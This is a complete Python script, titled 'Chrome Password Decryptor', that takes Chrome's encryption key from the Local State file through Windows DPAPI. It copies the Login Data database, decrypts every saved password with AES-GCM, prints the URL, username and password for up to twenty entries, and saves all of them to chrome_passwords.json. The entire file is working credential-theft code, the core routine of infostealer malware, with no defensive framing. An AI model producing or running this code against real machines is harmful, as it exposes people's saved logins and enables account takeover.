import sys, json, os, sqlite3, shutil, tempfile, hashlib, base64
from pathlib import Path
try:
    from Cryptodome.Cipher import AES
    import win32crypt
    HAS_CRYPTO = True
except:
    try:
        from Crypto.Cipher import AES
        import win32crypt
        HAS_CRYPTO = True
    except:
        HAS_CRYPTO = False

CHROME_LOGIN_DB = os.path.expanduser('~') + r'\AppData\Local\Google\Chrome\User Data\Default\Login Data'
CHROME_LOCAL_STATE = os.path.expanduser('~') + r'\AppData\Local\Google\Chrome\User Data\Local State'

def get_encryption_key():
    with open(CHROME_LOCAL_STATE, 'r') as f:
        state = json.load(f)
    encrypted_key = base64.b64decode(state['os_crypt']['encrypted_key'])
    encrypted_key = encrypted_key[5:]
    return win32crypt.CryptUnprotectData(encrypted_key, None, None, None, 0)[1]

def decrypt_password(ciphertext, key):
    try:
        nonce = ciphertext[3:15]
        tag = ciphertext[-16:]
        cipher = AES.new(key, AES.MODE_GCM, nonce=nonce)
        return cipher.decrypt_and_verify(ciphertext[15:-16], tag).decode()
    except:
        return None

def extract():
    if not Path(CHROME_LOGIN_DB).exists():
        return {'error': 'Chrome Login Data not found'}
    tmp = tempfile.NamedTemporaryFile(delete=False, suffix='.db')
    shutil.copy2(CHROME_LOGIN_DB, tmp.name)
    key = get_encryption_key()
    conn = sqlite3.connect(tmp.name)
    results = []
    for row in conn.execute("SELECT origin_url, username_value, password_value FROM logins"):
        url, user, pwd_enc = row
        pwd = decrypt_password(pwd_enc, key) if pwd_enc else None
        results.append({'url': url, 'username': user, 'password': pwd})
    conn.close(); os.unlink(tmp.name)
    return results

def main():
    if not HAS_CRYPTO:
        print("Install: pip install pycryptodome pywin32"); sys.exit(1)
    print("Chrome Password Decryptor\n" + "="*60)
    creds = extract()
    if isinstance(creds, dict) and 'error' in creds:
        print(f"Error: {creds['error']}"); sys.exit(1)
    print(f"Found {len(creds)} saved credentials\n")
    for c in creds[:20]:
        print(f"  URL:      {c['url']}")
        print(f"  Username: {c['username']}")
        print(f"  Password: {c['password'] or 'N/A'}\n")
    json.dump(creds, open('chrome_passwords.json', 'w'), indent=2)
    print("Saved to chrome_passwords.json")

if __name__ == '__main__': main()
